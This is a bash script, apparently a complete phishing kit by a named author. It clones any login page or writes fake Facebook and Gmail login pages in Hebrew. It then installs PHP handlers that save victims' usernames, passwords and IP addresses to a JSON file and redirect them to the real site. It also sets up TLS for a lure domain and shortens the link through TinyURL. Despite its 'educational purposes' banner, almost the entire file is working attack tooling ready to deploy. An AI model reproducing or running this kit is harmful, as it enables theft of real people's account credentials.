#!/bin/bash
clear
GREEN='\e[1;92m'

echo -e "${GREEN}"

echo "╔════════════════════════════════════════════════════════════╗"
echo "║                                                            ║"
echo "║  ██████╗ ██╗  ██╗██╗███████╗██╗  ██╗██╗███╗   ██╗ ██████╗  ║"
echo "║  ██╔══██╗██║  ██║██║██╔════╝██║  ██║██║████╗  ██║██╔════╝  ║"
echo "║  ██████╔╝███████║██║███████╗███████║██║██╔██╗ ██║██║  ███╗ ║"
echo "║  ██╔═══╝ ██╔══██║██║╚════██║██╔══██║██║██║╚██╗██║██║   ██║ ║"
echo "║  ██║     ██║  ██║██║███████║██║  ██║██║██║ ╚████║╚██████╔╝ ║"
echo "║  ╚═╝     ╚═╝  ╚═╝╚═╝╚══════╝╚═╝  ╚═╝╚═╝╚═╝  ╚═══╝ ╚═════╝  ║"
echo "║                                                            ║"
echo "║                    By: Rotem Bacal                         ║"
echo "║                                                            ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo
echo "This script is designed for creating phishing pages for educational purposes."
echo

root_check=$(whoami)
if [ "$root_check" != "root" ]
then
echo "[!] Script must run as root! use sudo -i to switch to root."
exit
else
echo "[+] Running as root user, continuing..."
echo
fi
read -p "[*] Press enter to continue..."
clear

echo "[*] Required tools: wget, apache2, PHP and Certbot."
echo
echo "[+] Missing tools will be installed automatically."
echo
for tool in wget apache2 php certbot
do
tool_check=$(command -v $tool)
if [ -z "$tool_check" ]
then
echo "[-] $tool is not installed! installing..."
echo
apt install -y $tool &> /dev/null
echo "[+] $tool has been installed successfully."
echo
else
echo "[+] $tool is already installed, skipping installation."
echo
fi
done
read -p "[*] Press enter to continue..."
clear

function clone_website() {
	while true
	do
	read -p "Enter a website URL to clone (make sure it includes the http/https protocols): " url
	echo
	http_s_check=$(echo "$url" | awk -F ':' '{print $1}')
	if [ "$http_s_check" == "http" ] || [ "$http_s_check" == "https" ]
	then
	echo "[+] Target URL: $url"
	echo
	echo "[*] Cloning website, HTML Document will be saved at /var/www/html/index.html"
	echo
	if wget --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36" --no-check-certificate "$url" -O /var/www/html/index.html &> /dev/null
	then
	echo "[+] Cloning completed successfully."
	break
	else
	echo "[!] Cloning couldn't be completed, please try a different website."
	echo
	fi
	elif [ -z "$url" ]
	then
	echo "[-] You didn't enter a URL, please enter a valid URL"
	echo
	else
	echo "[!] You entered an invalid URL. please enter a valid one (e.g: http://example.com)"
	echo
	fi
	done
	while true
	do
	echo
	read -p "Please enter your custom PHP file name for capturing credentials: " custom_php
	echo
	php_check=$(echo "$custom_php" | awk -F '.' '{print $NF}')
	if [ "$php_check" == "php" ]
	then
	echo "[+] Custom PHP file: $custom_php"
	echo
	echo "[*] Creating PHP..."
	touch /var/www/html/"$custom_php"
	echo
	echo "[+] $custom_php created successfully: /var/www/html/$custom_php"
	echo
	break
	else
	echo "[-] Custom PHP file must have a .php extension, please try again"
	echo
	fi
	done
	echo "[*] Analyzing HTML document..."
	echo
	username_field=$(grep -iP '<input' /var/www/html/index.html | grep -iP 'type="(text|email)"' | grep -iP 'user|login|mail|id|name' | grep -oP 'name="\K[^"]+' | head -1)
	password_field=$(grep -iP 'type="password"' /var/www/html/index.html | grep -oP 'name="\K[^"]+' | head -1)
	if [ -z "$username_field" ] || [ -z "$password_field" ]; then
    echo "[-] Failed analyzing HTML document."
    echo
    echo "[*] Possible reasons: Hidden fields, JavaScript-based login, or unusual naming."
    echo
    read -p "Would you like to enter field names manually? (y/n): " manual_choice
    if [ "$manual_choice" != "y" ]; then
        exit 1
        fi
    read -p "Enter Username field name: " username_field
    echo
    read -p "Enter Password field name: " password_field
	echo "[*] Username field name: $username_field"
	echo "[*] Password field name: $password_field"
	echo
	else
    echo "[+] HTML document analysis completed successfully."
    echo
    echo "[*] Username field: $username_field"
    echo "[*] Password field: $password_field"
    echo
fi
echo "[*] Updating custom PHP file..."
	main_domain=$(echo "$url" | cut -d'/' -f1-3)
cat << EOF > /var/www/html/"$custom_php"
<?php
    \$file = "credentials.json";
    \$user = \$_POST["$username_field"];
    \$pass = \$_POST["$password_field"];
    \$ip = \$_SERVER['REMOTE_ADDR'];
    \$time = date("Y-m-d H:i:s");
    \$domain = "$main_domain";
    \$log_entry = ["time" => \$time, "ip" => \$ip, "user" => \$user, "pass" => \$pass];
    \$data = file_exists(\$file) ? json_decode(file_get_contents(\$file), true) : [];
    \$data[] = \$log_entry;
    file_put_contents(\$file, json_encode(\$data, JSON_PRETTY_PRINT));
    header("Location: \$domain");
    exit();
?>
EOF
echo
echo "[+] Custom PHP File configuration completed."
echo
local_host=$(hostname -I | awk '{print $1}')
final_target="http://$local_host/$custom_php"
echo "[*] Redirecting HTML form action to $final_target"
sed -i "s|action=\"[^\"]*\"|action=\"$final_target\"|g" /var/www/html/index.html
echo
echo "[*] Neutralizing client-side encryption/scripts..."
sed -i "s|onsubmit=\"[^\"]*\"||g" /var/www/html/index.html
echo
echo "[+] Done! The form will now send data to your IP."
echo
echo "[*] Creating JSON credential capture file..."
echo "[]" > /var/www/html/credentials.json
chown www-data:www-data /var/www/html/credentials.json /var/www/html/"$custom_php"
chmod 664 /var/www/html/credentials.json
echo "[+] JSON file created successfully with correct permissions."
echo
}

function builtin_template() {
    read -p "Choose between the following options: 1 - Facebook, 2 - Gmail: " template_choice
    echo
    case $template_choice in
    1)
        echo "[+] You chose Facebook, creating template..."
        cat << 'EOF' > /var/www/html/index.html
<!DOCTYPE html>
<html dir="rtl" lang="he">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook login</title>
    <style>
        body { font-family: Helvetica, Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-container { background: white; padding: 30px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1); width: 360px; text-align: center; }
        input { width: 90%; padding: 12px; margin: 10px 0; border: 1px solid #dddfe2; border-radius: 6px; font-size: 14px; }
        button { width: 97%; padding: 12px; background-color: #1877f2; border: none; border-radius: 6px; color: white; font-size: 18px; font-weight: bold; cursor: pointer; margin-top: 10px; }
        .footer { margin-top: 20px; font-size: 14px; color: #1877f2; text-decoration: none; display: block; }
    </style>
</head>
<body>
    <div class="login-container">
        <h1 style="color: #1877f2; font-size: 45px; font-weight: bold; margin: 0;">facebook</h1>
        <form action="facebook.php" method="post">
            <input type="text" name="email" placeholder="Email address" required>
            <input type="password" name="pass" placeholder="Password" required>
            <button type="submit">Login</button>
        </form>
        <a href="#" class="footer">Forgot your password?</a>
    </div>
</body>
</html>
EOF
        cat << EOF > /var/www/html/facebook.php
<?php
\$file = "credentials.json";
\$user = \$_POST["email"];
\$pass = \$_POST["pass"];
\$ip = \$_SERVER['REMOTE_ADDR'];
\$time = date("Y-m-d H:i:s");
\$domain = "https://www.facebook.com";

\$log_entry = ["time" => \$time, "ip" => \$ip, "user" => \$user, "pass" => \$pass, "platform" => "Facebook"];
\$data = file_exists(\$file) ? json_decode(file_get_contents(\$file), true) : [];
\$data[] = \$log_entry;

file_put_contents(\$file, json_encode(\$data, JSON_PRETTY_PRINT));
header("Location: \$domain");
exit();
?>
EOF
        ;;
    2)
        echo "[+] You chose Gmail, creating template..."
        cat << 'EOF' > /var/www/html/index.html
<!DOCTYPE html>
<html dir="rtl" lang="he">
<head>
    <meta charset="UTF-8">
    <title>Google - Login</title>
    <style>
        body { font-family: 'Segoe UI', Roboto, Arial, sans-serif; background-color: #f8f9fa; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .box { background: white; border: 1px solid #dadce0; border-radius: 8px; padding: 48px 40px; width: 380px; text-align: center; }
        .google-logo { font-size: 32px; font-weight: 500; margin-bottom: 10px; }
        input { width: 100%; padding: 13px; margin: 10px 0; border: 1px solid #dadce0; border-radius: 4px; box-sizing: border-box; }
        button { background: #1a73e8; color: white; border: none; padding: 10px 24px; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="box">
        <div class="google-logo">
            <span style="color: #4285F4;">G</span><span style="color: #EA4335;">o</span><span style="color: #FBBC05;">o</span><span style="color: #4285F4;">g</span><span style="color: #34A853;">l</span><span style="color: #EA4335;">e</span>
        </div>
        <h1>Login</h1>
        <p>Continue to Gmail</p>
        <form action="gmail.php" method="post">
            <input type="text" name="identifier" placeholder="Email" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Login</button>
        </form>
    </div>
</body>
</html>
EOF
        cat << EOF > /var/www/html/gmail.php
<?php
\$file = "credentials.json";
\$user = \$_POST["identifier"];
\$pass = \$_POST["password"];
\$ip = \$_SERVER['REMOTE_ADDR'];
\$time = date("Y-m-d H:i:s");
\$domain = "https://mail.google.com";

\$log_entry = ["time" => \$time, "ip" => \$ip, "user" => \$user, "pass" => \$pass, "platform" => "Gmail"];
\$data = file_exists(\$file) ? json_decode(file_get_contents(\$file), true) : [];
\$data[] = \$log_entry;

file_put_contents(\$file, json_encode(\$data, JSON_PRETTY_PRINT));
header("Location: \$domain");
exit();
?>
EOF
        ;;
    *)
        echo "[-] Invalid option."
        return 1
        ;;
    esac
    echo "[]" > /var/www/html/credentials.json
    chown www-data:www-data /var/www/html/credentials.json /var/www/html/*.php
    chmod 664 /var/www/html/credentials.json
    echo "[+] Done! Template and JSON capture ready."
    echo
}

read -p "Do you have a custom domain? (y/n): " has_domain
echo
if [ "$has_domain" == "y" ] || [ "$has_domain" == "Y" ]
then
    read -p "[*] Enter your domain name: (e.g: example.com): " domain_name
    echo
    echo "[*] Updating Apache configuration for $domain_name ..."
    sed -i "s/ServerName .*/ServerName $domain_name/" /etc/apache2/sites-available/000-default.conf &> /dev/null
    systemctl restart apache2
    echo
    echo "[*] Starting SSL configuration with Certbot..."
    echo
    certbot --apache -d "$domain_name" --non-interactive --agree-tos --register-unsafely-without-email &> /dev/null
    if [ $? -eq 0 ]
    then
        echo "[+] SSL certificate configured successfully for $domain_name!"
        echo
        target_url="https://$domain_name"
        echo "[*] Your phishing site is running on: $target_url"
    else
        echo "[-] Certbot failed. Please ensure your domain's DNS points to this IP and port 80 is open."
        echo
        echo "[!] Exiting setup as domain configuration is required."
        exit 1
    fi
else
    echo "[*] No domain provided. Continuing with HTTP over port 80."
    echo
    service apache2 restart
    port_80_check=$(netstat -antp | grep -E 'apache2|80' | grep -o "80" | head -n 1)
    if [ "$port_80_check" == "80" ]
    then
        echo "[+] Apache2 is successfully running on port 80."
        echo
        local_ip=$(hostname -I | awk '{print $1}')
        target_url="http://$local_ip"
        echo "[*] Your phishing site is running on: $target_url"
        echo
    else
        echo "[-] Failed configuring apache2 on port 80"
    fi
fi 
echo
read -p "[*] Press enter to continue..."
clear

echo "[*] Choose which phishing method you would like to use:"
echo "1) Custom login page - provide a custom login page of your own."
echo "2) Built-in templates - use built-in templates of a facebook login page or a gmail login page."
echo
read -p "[*] Enter your option: " method_choice
echo
case $method_choice in
1)
clone_website
;;
2)
builtin_template
;;
*)
echo
echo "[-] Invalid option."
exit 1
;;
esac

echo
echo "Generating public short URL..."
short_url=$(curl -s https://tinyurl.com/api-create.php?url=$target_url)
echo "------------------------------------------------------------"
echo "[+] SETUP COMPLETE!"
echo "[*] Original URL: $target_url"
echo "[+] Shortened URL: $short_url" 
echo "[*] Captured credentials will be saved in: /var/www/html/credentials.json"
echo "------------------------------------------------------------"
